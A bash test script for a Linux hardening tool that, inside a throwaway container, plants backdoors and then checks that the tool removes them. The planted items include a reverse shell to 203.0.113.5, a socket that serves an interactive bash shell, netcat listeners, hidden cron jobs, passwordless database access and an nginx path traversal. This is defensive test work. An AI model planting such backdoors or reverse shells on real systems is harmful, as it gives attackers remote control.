#!/usr/bin/env bash
# Tests that need real running services. Runs inside a disposable container with systemd as PID 1
# (started by "run.sh live SYSTEM", never on a real machine). Usage: live.sh GROUP
set -uo pipefail
[[ -f /.dockerenv && -d /run/systemd/system ]] || { echo "Refusing to run outside a container with systemd (use run.sh live)." >&2; exit 1; }
HERE="$(cd "$(dirname "$0")" && pwd)"; S="${SCRIPT:-/repo/scripts/ccp-script.sh}"
FAILED=0
umask 022; export LC_ALL=C SUDO_USER=alice
check() { local label="$1"; shift; if "$@" >/dev/null 2>&1; then echo "PASS $label"; else echo "FAIL $label"; FAILED=1; fi; }
no() { ! "$@"; }
conf() { printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="bob"\nCRITICAL_SERVICES="%s"\n' "$1" > /root/t.conf; }
run() { local yes="$1"; shift; python3 "$HERE/drive.py" "$yes" -- bash "$S" --no-color --config /root/t.conf "$@" > /tmp/out 2>&1; }
out() { grep -qE -- "$1" /tmp/out; }
undo() { bash "$S" --undo "$(ls /root/cp-super/backups | tail -n1)" --no-color </dev/null > /tmp/undo 2>&1; }
active() { systemctl is-active --quiet "$1"; }
wait_for() { for _ in $(seq 20); do "$@" >/dev/null 2>&1 && return 0; sleep 0.5; done; return 1; }
only() { local u; for u in apache2 nginx mariadb postgresql vsftpd smbd nmbd nfs-server dovecot; do [[ " $* " == *" $u "* ]] || systemctl stop "$u" 2>/dev/null; done; }
web2() { [[ "$(curl -s -m 5 -o /dev/null -w '%{http_code}' -X "$1" "$2")" == "$3" ]]; }
web() { [[ "$(curl -s -m 5 -o /dev/null -w '%{http_code}' "$1")" == "$2" ]]; }
id alice >/dev/null 2>&1 || useradd -m -s /bin/bash alice; id bob >/dev/null 2>&1 || useradd -m -s /bin/bash bob
usermod -aG sudo alice; printf 'alice:Good!Pass2026x\nbob:Good!Pass2026x\n' | chpasswd
# Samba does not start without a network card; the namespace "far" plays another computer
ip link add v0 type veth peer name v1; ip netns add far; ip link set v1 netns far; ip addr add 10.9.9.1/24 brd + dev v0; ip link set v0 up
ip netns exec far sh -c 'ip addr add 10.9.9.2/24 dev v1; ip link set v1 up; ip link set lo up'
far() { ip netns exec far "$@"; }
sed -i '/\[::\]/d' /etc/nginx/sites-available/default; sed -i 's/^listen=NO/listen=YES/; s/^listen_ipv6=YES/#&/' /etc/vsftpd.conf   # no IPv6 here

case "${1:-}" in
units)   # planted services that come back by themselves
  conf ssh; wait_for active ssh
  D=/home/alice/.config/systemd/user; mkdir -p $D/default.target.wants
  printf '[Service]\nExecStart=/bin/bash -c "while :; do sleep 7 </dev/null; done; exec nc -l -p 4444"\nRestart=always\n[Install]\nWantedBy=default.target\n' > $D/uevil.service
  ln -s ../uevil.service $D/default.target.wants/; chown -R alice: /home/alice/.config; loginctl enable-linger alice
  printf '[Service]\nType=oneshot\nExecStart=/bin/bash -c "date >> /var/tmp/beacon; timeout 1 nc -l -p 4445; true"\n' > /etc/systemd/system/tevil.service
  printf '[Timer]\nOnActiveSec=1\nOnUnitActiveSec=2\nAccuracySec=1s\n[Install]\nWantedBy=timers.target\n' > /etc/systemd/system/tevil.timer
  systemctl daemon-reload; systemctl enable --now tevil.timer
  check "(plant) the timer runs" wait_for test -s /var/tmp/beacon
  check "(plant) the user service runs" wait_for pgrep -u alice -f 'l -p 4444'
  run 'NOPE' --apply --only backdoors; check "nothing is stopped without a yes" active tevil.timer
  run "Disable and stop '" --apply --only backdoors
  check "both are reported as FIXED" test "$(grep -cE '^\[FIXED\].*Disabled (tevil|uevil).service' /tmp/out)" = 2
  check "the timer is stopped" no active tevil.timer
  n="$(wc -l < /var/tmp/beacon)"; sleep 6; check "...so the service does not start again" test "$n" = "$(wc -l < /var/tmp/beacon)"
  check "the user service is gone" no pgrep -u alice -f 'l -p 4444'
  check "...and does not start at the next login" no test -e $D/default.target.wants/uevil.service -o -e $D/uevil.service
  undo; check "--undo gives the unit files back" test -f $D/uevil.service -a -L $D/default.target.wants/uevil.service
  check "--undo gives the timer back" systemctl is-enabled --quiet tevil.timer
  ;;
login)   # yes to every question, then sign in over the network like a real user
  conf "ssh apache2 samba"; echo 'NEW_PASSWORD="Good!Pass2026x"' >> /root/t.conf; systemctl restart nmbd smbd; wait_for active ssh
  printf '#!/bin/sh\necho "Good!Pass2026x"\n' > /tmp/pw; chmod 755 /tmp/pw
  sign_in() { far env SSH_ASKPASS=/tmp/pw SSH_ASKPASS_REQUIRE=force DISPLAY=:0 setsid -w timeout 40 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no "$1@10.9.9.1" "$2" </dev/null 2>/dev/null; }
  check "(plant) bob can sign in before" test "$(sign_in bob id\ -un)" = bob
  DRIVE_LIMIT=250 run '.' --apply
  check "the complete run reached its end" out 'Undo cmd:'
  systemctl restart ssh; wait_for active ssh
  check "bob signs in over SSH with a password" test "$(sign_in bob id\ -un)" = bob
  check "alice signs in and still has sudo" test "$(sign_in alice 'echo "Good!Pass2026x" | sudo -S -p "" id -u')" = 0
  check "a wrong password is refused" no far env SSH_ASKPASS=/bin/date SSH_ASKPASS_REQUIRE=force DISPLAY=:0 setsid -w timeout 40 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no bob@10.9.9.1 true
  check "the web server answers from another computer" far curl -s -m 5 -o /dev/null http://10.9.9.1/
  check "Samba answers from another computer" far timeout 5 bash -c '</dev/tcp/10.9.9.1/445'
  check "a port nobody needs is closed" no far timeout 5 bash -c '</dev/tcp/10.9.9.1/3306'
  undo; systemctl restart ssh; wait_for active ssh
  check "after --undo bob can sign in too" test "$(sign_in bob id\ -un)" = bob
  ;;
undo)    # services, masked units and Samba users
  conf ssh; systemctl restart nmbd smbd; wait_for active smbd; (echo x; echo x) | smbpasswd -a -s bob; useradd mallory; (echo x; echo x) | smbpasswd -a -s mallory
  check "(plant) smbd runs" active smbd
  run 'Stop and disable:.*smbd|ctrl-alt' --apply --only services,desktop
  check "smbd is stopped" no active smbd; check "ctrl-alt-del is masked" test "$(systemctl is-enabled ctrl-alt-del.target)" = masked
  undo; check "--undo starts smbd again" active smbd; check "...and enables it" systemctl is-enabled --quiet smbd
  check "--undo unmasks ctrl-alt-del" no test "$(systemctl is-enabled ctrl-alt-del.target)" = masked
  conf "ssh samba"; run 'Samba user' --apply --only apps
  check "the unauthorized Samba user is removed" no grep -q '^mallory' < <(pdbedit -L)
  undo; check "--undo brings the Samba user back" grep -q '^mallory' < <(pdbedit -L)
  check "...and smbd runs" active smbd
  ;;
nfs)     # a purge that would take the critical service with it
  conf "ssh nfs"; echo '/srv 10.0.0.0/8(ro)' > /etc/exports
  run 'rpcbind' --apply --only services
  check "nfs-kernel-server is still installed" dpkg -s nfs-kernel-server
  check "rpcbind stays and the reason is given" out 'rpcbind stays.*nfs'
  check "/etc/exports is still there" test -s /etc/exports
  conf ssh; run 'Stop and disable:.*nfs|Safely purge: *nfs-kernel' --apply --only services
  check "without nfs in the README it can be removed" no test -e /usr/sbin/rpc.nfsd
  undo; check "...and --undo has a copy of /etc/exports" test -s /etc/exports
  ;;
web)     # Apache must survive a restart, Nginx must keep its sites
  only apache2; conf "ssh apache2 nginx"
  sed -i 's|DocumentRoot.*|&\n<Directory /var/www/html>\nOptions Indexes\nIndexOptions FancyIndexing\n</Directory>|' /etc/apache2/sites-available/000-default.conf
  systemctl restart apache2; check "(plant) Apache runs" web 127.0.0.1/ 200
  printf 'server {\n listen 8081;\n location /api { return 200 "ok"; }\n location /img/ {\n  alias /var/www/img/;\n }\n location /doc {\n  alias /var/www/doc/;\n }\n}\n' > /etc/nginx/conf.d/app.conf
  mkdir -p /var/www/doc; echo page > /var/www/doc/index.html; echo secret > /var/www/secret.txt
  sed -i 's/listen 80 /listen 8080 /' /etc/nginx/sites-available/default; systemctl restart nginx
  check "(plant) the API answers" web 127.0.0.1:8081/api 200
  paths() { local u; for u in /doc /doc?a=1 /doc/ /doc/index.html /doc/none; do curl -s -o /dev/null --path-as-is -w "$u %{http_code} %{redirect_url}\n" "127.0.0.1:8081$u"; done; }
  paths > /tmp/before; check "(plant) files outside the folder can be read" web 127.0.0.1:8081/doc../secret.txt 200
  run 'Harden (Apache2|Nginx)' --apply --only apps
  systemctl restart apache2 nginx
  check "Apache starts again" web 127.0.0.1/ 200
  check "the API still answers" web 127.0.0.1:8081/api 200
  check "the hole is closed" web 127.0.0.1:8081/doc../secret.txt 404
  paths > /tmp/after; check "...and every other address answers as before, also without the last slash" diff /tmp/before /tmp/after
  undo; systemctl restart apache2 nginx; check "both run after --undo" active apache2; check "...the API too" web 127.0.0.1:8081/api 200
  ;;
database)
  only mariadb postgresql; systemctl start mariadb postgresql; conf "ssh postgresql mysql"; H="$(ls /etc/postgresql/*/main/pg_hba.conf)"
  sed -i -E 's/^(local .*)peer/\1trust/; s/^(host .*)scram-sha-256/\1trust/' "$H"
  systemctl restart postgresql; pg() { runuser -u postgres -- psql -w -Atc "$1"; }; cd /
  wait_for pg 'select 1'; pg 'create role app login'; pg "create role known login password 'Pw!12345'"; pg 'create database app'
  tcp() { PGPASSWORD="$2" psql -w -h 127.0.0.1 -U "$1" -Atc 'select 1' app; }
  check "(plant) trust lets everybody in" tcp app ''
  run "Replace 'trust'" --apply --only apps
  check "the role without a password is named first" out 'role\(s\) without a password: app '
  check "no trust line is left" no grep -qE '^(local|host).*trust' "$H"
  check "the administrator can still log in" pg 'select 1'
  check "a role with a password still works" tcp known 'Pw!12345'
  check "a role without one does not get in" no tcp app ''
  pg "alter role app password 'New!12345'"; check "...until it has one" tcp app 'New!12345'
  cp "$H" /tmp/h; sed -i -E 's/^(host .*)scram-sha-256/\1trust/' "$H"; pg "set password_encryption = 'md5'; alter role known password 'Pw!12345'"; systemctl reload postgresql
  run "Replace 'trust'" --apply --only apps; check "a password stored as MD5 keeps working" tcp known 'Pw!12345'
  printf '[mysqld]\nskip-grant-tables\n' > /etc/mysql/conf.d/z.cnf; systemctl restart mariadb
  my() { mysql -h 127.0.0.1 -u whoever -Nse 'select 1'; }; check "(plant) MySQL lets everybody in" my
  run 'Comment out these' --apply --only apps
  check "MySQL asks for a password again" no my; check "...and root on this computer still works" mysql -e 'select 1'
  ;;
firewall)   # seen from another computer
  only nginx vsftpd; conf "ssh nginx vsftpd"
  systemctl stop apache2; printf 'server { listen 8081; return 200 "ok"; }\nserver { listen 127.0.0.1:8082; return 200 "ok"; }\n' > /etc/nginx/conf.d/a.conf; systemctl restart nginx vsftpd
  cp /bin/nc.openbsd /usr/local/lib/nginx; (/usr/local/lib/nginx -lk 7777 >/dev/null 2>&1 &)   # a stranger with the same name
  mkdir -p /etc/systemd/system/ssh.socket.d; printf '[Socket]\nListenStream=\nListenStream=2222\n' > /etc/systemd/system/ssh.socket.d/p.conf
  systemctl daemon-reload; systemctl disable --now ssh; systemctl enable --now ssh.socket
  ufw deny 80; ufw deny 8081/tcp   # stored rules, active as soon as UFW is on
  check "(plant) port 8081 is reachable" far curl -s -m 4 10.9.9.1:8081
  run 'Enforce UFW|passive ports|Allow critical port' --apply --only firewall
  check "UFW is on" grep -q 'Status: active' < <(ufw status)
  check "the web server on port 80 is reachable" far curl -s -m 4 10.9.9.1:80
  check "...its second port too" far curl -s -m 4 10.9.9.1:8081
  check "...and it was named" out "nginx.*8081/tcp"
  check "SSH on its socket port is reachable" far timeout 4 bash -c 'exec 3<>/dev/tcp/10.9.9.1/2222; head -c 3 <&3 | grep -q SSH'
  check "a port of an unpackaged 'nginx' stays closed" no far timeout 3 bash -c 'exec 3<>/dev/tcp/10.9.9.1/7777'
  check "a port on 127.0.0.1 is not opened" no grep -qE '^(8082|7777)' < <(ufw status)
  check "an FTP listing works through the firewall" far curl -s -m 8 -u 'bob:Good!Pass2026x' ftp://10.9.9.1/
  run NOPE --audit --only firewall; check "the next audit has nothing to say about ports" no out 'port .*(may not|blocks)|passive transfers'
  ;;
services)  # a service that dies at once is not "started"; updates that are switched off elsewhere
  conf "ssh vsftpd"; systemctl disable --now vsftpd; echo 'bogus_option=YES' >> /etc/vsftpd.conf
  run 'Enable and start|Harden /etc/vsftpd' --apply --only services,apps
  check "a dead service is not called started" no out 'FIXED.*Started vsftpd'
  check "...the user is told" out 'WARN.*vsftpd.*not stay running'
  sed -i '/bogus/d' /etc/vsftpd.conf; systemctl reset-failed vsftpd; run 'Enable and start' --apply --only services
  check "a good one is started" active vsftpd; check "...and reported" out 'FIXED.*Started vsftpd'
  systemctl stop apache2; systemctl mask apache2; conf "ssh apache2"; only; run 'Enable and start' --apply --only services
  check "a masked critical service is started" active apache2
  printf 'APT::Periodic::Enable "0";\nAPT::Periodic::Unattended-Upgrade "0";\n' > /etc/apt/apt.conf.d/99zz; systemctl mask --now apt-daily.timer apt-daily-upgrade.timer
  run NOPE --audit --only updates; check "switched off updates are reported" out 'HIGH.*Enable is 0.*apt-daily.timer is masked'
  run 'daily automatic' --apply --only updates; check "the timers run again" active apt-daily-upgrade.timer
  check "...and it is reported" out 'FIXED.*daily automatic'
  run 'daily automatic' --apply --only updates; check "nothing left to do: no question" no out 'Configure daily'
  apt-get remove -y apparmor >/dev/null 2>&1; run 'Install AppArmor' --apply --only apparmor   # no network: cannot be installed
  check "AppArmor that is not there is not called active" no out 'AppArmor service is enabled/active'
  ;;
effect)   # a setting counts only if the running service uses it
  only apache2 nginx mariadb postgresql; systemctl start mariadb postgresql; conf "ssh apache2 nginx mysql postgresql"; pg() { runuser -u postgres -- psql -w -Atc "$1"; }; cd /
  printf 'ServerTokens Full\nTraceEnable On\n' > /etc/apache2/conf-enabled/zz-local.conf; systemctl restart apache2
  sed -i 's/listen 80 /listen 8080 /' /etc/nginx/sites-available/default; mkdir -p /home/bob/public_html; echo SHOP > /home/bob/public_html/index.html; chmod 755 /home/bob
  printf 'server {\n listen 8081;\n server_tokens on;\n root /home/bob/public_html;\n}\n' > /etc/nginx/conf.d/s.conf; systemctl restart nginx
  printf '[mysqld]\nbind_address = 0.0.0.0\n' > /etc/mysql/mariadb.conf.d/99-app.cnf; systemctl restart mariadb; mysql -e "create user app@'%'; grant all on *.* to app@'%'"
  pg "alter system set listen_addresses='*'"; pg "create role export superuser login password 'x'"; systemctl restart postgresql
  printf 'net/ipv4/ip_forward=1\n' >> /etc/ufw/sysctl.conf; printf 'net/ipv4/tcp_syncookies = 0\n-net.ipv4.conf.all.log_martians=0\n' > /etc/sysctl.d/zz-x.conf
  open_to() { ss -tlnH | awk '{print $4}' | grep -qE "^(0.0.0.0|\\*|\\[::\\]):$1\$"; }
  check "(plant) the databases listen to the network" sh -c 'ss -tlnH | grep -q "0.0.0.0:3306" && ss -tlnH | grep -q "0.0.0.0:5432"'
  run 'Harden (Apache2|Nginx)|accept only connections|superuser right|Delete the database account|sysctl settings' --apply --only apps,kernel
  sleep 1; check "Apache hides its version" no sh -c 'curl -sI 127.0.0.1/ | grep -i "^server:.*[0-9]"'; check "...and refuses TRACE" web2 TRACE 127.0.0.1/ 405
  check "Nginx hides its version" no sh -c 'curl -sI 127.0.0.1:8081/ | grep -i "^server:.*[0-9]"'; check "...and still offers the site in a home folder" sh -c 'curl -s 127.0.0.1:8081/ | grep -q SHOP'
  check "MariaDB listens only here" no open_to 3306; check "...and runs" mysql -e 'select 1'
  check "PostgreSQL listens only here" no open_to 5432; check "...and runs" pg 'select 1'
  check "the open database account is gone" test "$(mysql -N -e "select count(*) from mysql.user where user='app'")" = 0
  check "'export' is no superuser" test "$(pg "select rolsuper from pg_roles where rolname='export'")" = f
  check "no file switches forwarding on" no grep -rhE '^-?net[./]ipv4[./]ip_forward *= *1' /etc/sysctl.conf /etc/sysctl.d /etc/ufw/sysctl.conf
  check "...or syncookies off" no grep -rhE '^-?net[./]ipv4[./]tcp_syncookies *= *0' /etc/sysctl.conf /etc/sysctl.d /etc/ufw/sysctl.conf
  undo; systemctl restart mariadb postgresql; check "--undo: the databases are open again" open_to 5432; check "...both" open_to 3306
  ;;
boot)     # what a restart would change, options outside sshd_config, and services that belong to no package
  only; conf "ssh shopd"; mkdir -p /opt/shop
  printf 'from http.server import *\nHTTPServer(("0.0.0.0", 9000), SimpleHTTPRequestHandler).serve_forever()\n' > /opt/shop/app.py
  printf '[Service]\nExecStart=/usr/bin/python3 /opt/shop/app.py\nRestart=always\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/shopd.service; sed 's/shop.app/evil\/e/; s/shop/evil/' /etc/systemd/system/shopd.service > /dev/null
  mkdir -p /opt/evil; sed 's/9000/9001/' /opt/shop/app.py > /opt/evil/e.py; sed 's~/opt/shop/app.py~/opt/evil/e.py~' /etc/systemd/system/shopd.service > /opt/evil/helperd.service; systemctl link /opt/evil/helperd.service
  sed 's/9000/9002/' /opt/shop/app.py > /usr/lib/openssh/relay; mkdir -p /usr/lib/systemd/system/ssh.service.d; sed -i '1i #!/usr/bin/python3\nimport os\nif os.fork(): os._exit(0)\nos.setsid()' /usr/lib/openssh/relay; chmod 755 /usr/lib/openssh/relay   # listens as "relay", not as python3
  printf '[Service]\nExecStartPost=-/usr/lib/openssh/relay\n' > /usr/lib/systemd/system/ssh.service.d/oom.conf
  systemctl daemon-reload; systemctl enable --now shopd helperd; echo 'SSHD_OPTS="-o PermitRootLogin=yes -o Port=2200"' > /etc/default/ssh; systemctl disable ufw; systemctl restart ssh; sleep 2
  check "(plant) three programs listen" sh -c 'for p in 9000 9001 9002; do curl -s -o /dev/null 127.0.0.1:$p/ || exit 1; done'
  run 'Enforce UFW|SSHD_OPTS|Harden /etc/ssh|Kill|Stop|Disable|Remove|delete|Comment out|Take these' --apply --only firewall,ssh,backdoors
  check "the critical service that is a script still runs" web 127.0.0.1:9000/ 200; check "...its port is open in the firewall" grep -q '^9000/tcp *ALLOW' < <(ufw status)
  sleep 3; check "a linked foreign service is gone for good" no web 127.0.0.1:9001/ 200; check "...also after a restart" no systemctl is-enabled helperd
  systemctl restart ssh; sleep 1; check "a program started by a drop-in of SSH is gone, also after restarting SSH" no web 127.0.0.1:9002/ 200; check "...SSH runs" active ssh
  check "SSH starts without options that win over its file" no sh -c 'tr "\0" " " < /proc/$(systemctl show -p MainPID --value ssh)/cmdline | grep -q PermitRootLogin'
  check "...but on the port that was given there" sh -c 'ss -tlnH | grep -q ":2200 "'
  check "UFW starts at boot" systemctl is-enabled ufw
  ufw allow 4444/tcp >/dev/null; ufw route allow in on lo out on lo >/dev/null; run 'Delete this rule' --apply --only firewall
  check "extra rules are deleted, routed ones too" no grep -qE '4444|FWD' < <(ufw status); undo; check "...and come back with --undo" grep -q 4444 < <(ufw status); mv /root/cp-super/backups/"$(ls /root/cp-super/backups | tail -n1)" /tmp/
  undo; sleep 2; check "UFW does not start at boot again after --undo" no systemctl is-enabled ufw; check "--undo starts the foreign service again" web 127.0.0.1:9001/ 200
  ;;
lost)     # an update stops a service and does not start it again (openssh-server on Mint 22 and Ubuntu 24.04)
  only; systemctl start ssh cron; systemctl enable cron; systemctl disable ssh; sleep 1; check "(plant) SSH runs, but only on demand" active ssh
  cat > /root/lost.sh <<'E'
source "$SCRIPT"; NO_COLOR=1; setup_colors; init_workdir; set +e; MODE=apply; CRITICAL_SERVICES=ssh; before="$(running_services)"
systemctl stop ssh cron; systemctl stop "$1"; start_lost_services "$before"
E
  systemctl list-unit-files postgresql.service nginx.service --no-legend | awk '{print $1}' | head -n 1 > /root/other; read -r other < /root/other; systemctl start "$other"; systemctl disable "$other"
  SCRIPT="$S" bash /root/lost.sh "$other" > /root/lost.txt 2>&1; cut -c1-200 /root/lost.txt
  check "SSH is a critical service and runs again" active ssh; check "...an enabled service too" active cron; check "...one that is neither stays off" no active "$other"
  ;;
planted)  # traps of a hard practice image: a socket that starts a template, hidden jobs, a second SSH port, database accounts of removed people
  only mariadb; conf "ssh mysql"; useradd -m vex 2>/dev/null; systemctl start mariadb cron ssh
  printf '[Socket]\nListenStream=8443\nAccept=yes\n[Install]\nWantedBy=sockets.target\n' > /etc/systemd/system/web-notify.socket
  printf '[Service]\nExecStart=-/bin/bash -i\nStandardInput=socket\n' > /etc/systemd/system/web-notify@.service
  printf '[Socket]\nListenStream=8444\nAccept=yes\n[Install]\nWantedBy=sockets.target\n' > /etc/systemd/system/shop.socket
  printf '[Service]\nExecStart=-/usr/bin/date\nStandardOutput=socket\n' > /etc/systemd/system/shop@.service
  systemctl daemon-reload; systemctl enable --now web-notify.socket shop.socket
  mkdir -p /home/vex/.config/systemd/user; printf '[Service]\nExecStart=/bin/bash -c "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"\n' > /home/vex/.config/systemd/user/update-helper.service; chown -R vex: /home/vex
  printf '*/5 * * * * root /usr/bin/true\n' > /etc/cron.d/.sync; printf 'Port 22\nPort 2222\n' >> /etc/ssh/sshd_config; systemctl restart ssh
  mysql -e "CREATE DATABASE shop; CREATE USER vex@localhost IDENTIFIED BY 'x'; GRANT ALL ON *.* TO vex@localhost; CREATE USER shop@localhost IDENTIFIED BY 'x'; GRANT ALL ON shop.* TO shop@localhost;"
  sleep 1; port() { ss -tlnH | awk '{print $4}' | grep -q ":$1\$"; }
  check "(plant) all traps are set" sh -c 'for p in 22 2222 8443 8444; do ss -tlnH | grep -q ":$p " || exit 1; done'
  printf 'Critical services:\nSSH (port 22)\nMySQL\n' > /root/readme.txt
  run 'Delete vex|vex|web-notify|update-helper|hidden file|Take port|Delete the database account|Enforce UFW' --apply --readme /root/readme.txt --only users,firewall,services,apps,backdoors
  check "the socket that starts a shell is closed" no port 8443; check "...its files are gone" no ls /etc/systemd/system/web-notify.socket "/etc/systemd/system/web-notify@.service"
  check "a socket of a harmless service still answers" port 8444
  check "the user service of a removed account is gone" no test -e /home/vex/.config/systemd/user/update-helper.service
  check "a hidden timed job is gone" no test -e /etc/cron.d/.sync; check "...the one of the package stays" test -e /etc/cron.d/.placeholder
  check "SSH listens only on the port in the README" port 22; check "...not on the second one" no port 2222; check "...and runs" active ssh
  accs="$(mysql -N -B -e 'SELECT User FROM mysql.user')"; check "the database account of the removed person is gone" no grep -qx vex <<< "$accs"; check "...the one of the shop stays" grep -qx shop <<< "$accs"
  grep -aE 'web-notify|2222|\.sync|vex@|NOT \(fully' /tmp/out | sed 's/\x1b\[[0-9;]*m//g' | cut -c1-200
  undo; sleep 1; check "--undo: both files are back" ls /etc/systemd/system/web-notify.socket /etc/cron.d/.sync
  ;;
early)    # a service that is too early at boot: it failed, and works later without any change
  only nginx; conf "ssh nginx"; systemctl enable nginx; printf 'server { listen 8099; location / { proxy_pass http://later.test:80; } }\n' > /etc/nginx/conf.d/up.conf; systemctl restart nginx; sleep 1
  check "(plant) nginx failed: it does not find a name yet" systemctl is-failed nginx; echo '127.0.0.1 later.test' >> /etc/hosts
  run 'again|critical service .nginx|wait for the network' --apply --only services; check "it runs again" active nginx; check "...and waits for the network from now on" grep -q network-online /etc/systemd/system/nginx.service.d/ccp-later.conf
  check "...systemd knows it" sh -c 'systemctl show nginx -p Restart --value | grep -qx on-failure'
  # the same fault once more: this time it repairs itself
  grep -v later.test /etc/hosts > /tmp/h; cat /tmp/h > /etc/hosts; systemctl stop nginx; systemctl start nginx --no-block; sleep 3; check "(plant) it cannot start" no active nginx; echo '127.0.0.1 later.test' >> /etc/hosts; sleep 9; check "it starts by itself as soon as the name is there" active nginx
  undo; check "--undo: the file for systemd is gone" no test -e /etc/systemd/system/nginx.service.d/ccp-later.conf
  ;;
loop)     # Filebeat -> Logstash -> system log -> Filebeat, played by two small services
  only; conf "ssh logstash filebeat"; mkdir -p /etc/filebeat/modules.d /etc/logstash; printf 'output.logstash:\n  hosts: ["localhost:5044"]\n' > /etc/filebeat/filebeat.yml; touch /etc/filebeat/modules.d/system.yml
  # like the real pair: for each new line of the log, one error that repeats the line
  printf '#!/bin/bash\ntail -n 0 -F /var/log/syslog 2>/dev/null | while IFS= read -r l; do echo "WARN could not index: ${l:0:300}"; done\n' > /opt/ls.sh; chmod 755 /opt/ls.sh
  printf '[Service]\nExecStart=/opt/ls.sh\nSyslogIdentifier=logstash\n' > /etc/systemd/system/logstash.service; systemctl daemon-reload; systemctl enable --now rsyslog; systemctl start logstash; sleep 2
  size() { stat -c %s /var/log/syslog; }; for i in $(seq 40); do logger -t test "first message $i, long enough to look like a real one: $(printf 'x%.0s' $(seq 150))"; done; sleep 4; a=$(size); sleep 4; b=$(size); check "(plant) the log grows without end ($(( (b - a) / 4 )) bytes a second)" test $((b - a)) -gt 20000
  run 'Leave the messages' --apply --only logging; check "the circle is named" out 'around in a circle'; sleep 2; a=$(size); logger -t test "second message"; sleep 5; b=$(size); check "the log does not grow any more ($((b - a)) bytes)" test $((b - a)) -lt 5000
  check "...other messages still arrive" grep -q 'second message' /var/log/syslog; check "...Logstash still runs, its messages are in the journal" sh -c 'systemctl is-active -q logstash && journalctl -u logstash -n 5 | grep -q "could not index.*second message"'
  systemctl restart rsyslog; logger -t test "third message"; sleep 4; a=$(size); sleep 4; check "...also after a restart of the log service" test $(( $(size) - a )) -lt 5000; systemctl stop logstash
  ;;
*) echo "Unknown group: ${1:-}" >&2; exit 2 ;;
esac
exit "$FAILED"
